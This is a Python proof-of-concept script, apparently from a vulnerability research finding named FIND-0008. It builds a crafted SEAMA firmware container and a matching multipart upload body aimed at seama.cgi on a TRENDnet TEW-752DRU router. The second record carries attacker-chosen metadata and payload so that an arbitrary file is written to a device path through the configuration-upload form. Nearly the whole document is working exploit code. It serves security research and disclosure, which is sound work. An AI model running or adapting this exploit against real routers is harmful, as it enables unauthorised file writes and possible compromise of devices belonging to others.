#!/usr/bin/env python3
"""FIND-0008: build a crafted SEAMA container + multipart/form-data body for
seama.cgi.

SEAMA on-disk layout (confirmed byte-for-byte against the vendor image
TEW752DRU_FW103B01.bin, see findings/FIND-0008/analysis.md 证据 E1):

    struct rec {                       /* 12 bytes */
        uint32  magic;      /* LE 0x17A4A35E -> file bytes 5E A3 A4 17 */
        uint16  reserved;   /* 0 */
        uint16  metasize;   /* BE */
        uint32  imagesize;  /* BE */
    };                                  /* if imagesize != 0: 16-byte MD5 of the payload */
                                        /* metasize bytes of NUL-separated key=value metadata */
                                        /* imagesize bytes of payload */

usage: gen_poc.py <out-body> <out-seama> [dev-path] [payload-file]
"""
import hashlib
import struct
import sys

MAGIC = b'\x5e\xa3\xa4\x17'
IMAGE_SIGN = b'wrgnd23_trendnet_tew752dru'


def rec(meta: bytes, payload: bytes) -> bytes:
    hdr = MAGIC + b'\x00\x00' + struct.pack('>H', len(meta)) + struct.pack('>I', len(payload))
    out = hdr
    if payload:
        out += hashlib.md5(payload).digest()
    out += meta
    out += payload
    return out


def main():
    body_out = sys.argv[1]
    seama_out = sys.argv[2]
    devpath = sys.argv[3] if len(sys.argv) > 3 else '/out/PWNED_BY_SEAMA'
    payload = (sys.argv[4].encode() if len(sys.argv) > 4
               else b'PWNED-BY-FIND-0008 %s\n' % devpath.encode())

    # record 1: signature only (imagesize == 0), exactly like the vendor image
    m1 = b'signature=' + IMAGE_SIGN + b'\x00'
    m1 += b'\x00' * ((4 - len(m1) % 4) % 4)          # 40 bytes total, as in the stock image
    # record 2: attacker metadata + attacker payload
    m2 = b'dev=' + devpath.encode() + b'\x00' + b'noheader=1\x00'

    img = rec(m1, b'') + rec(m2, payload)
    open(seama_out, 'wb').write(img)

    # minimal multipart body matching htdocs/webinc/body/tools_system.php
    B = '----FIND0008BOUNDARY'
    parts = []
    for name, val in (('REPORT_METHOD', '301'), ('REPORT', 'tools_sys_ulcfg.php')):
        parts.append(('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n'
                      % (B, name, val)).encode())
    parts.append(('--%s\r\nContent-Disposition: form-data; name="sealpac"; '
                  'filename="config.bin"\r\nContent-Type: application/octet-stream\r\n\r\n'
                  % B).encode())
    parts.append(img)
    parts.append(('\r\n--%s--\r\n' % B).encode())
    body = b''.join(parts)
    open(body_out, 'wb').write(body)

    print('seama image : %d bytes -> %s' % (len(img), seama_out))
    print('  rec1 meta : %r' % m1)
    print('  rec2 meta : %r  payload=%d bytes md5=%s'
          % (m2, len(payload), hashlib.md5(payload).hexdigest()))
    print('body        : %d bytes -> %s  (boundary=%s)' % (len(body), body_out, B))
    print('CONTENT_TYPE=multipart/form-data; boundary=%s' % B)
    print('CONTENT_LENGTH=%d' % len(body))


if __name__ == '__main__':
    main()
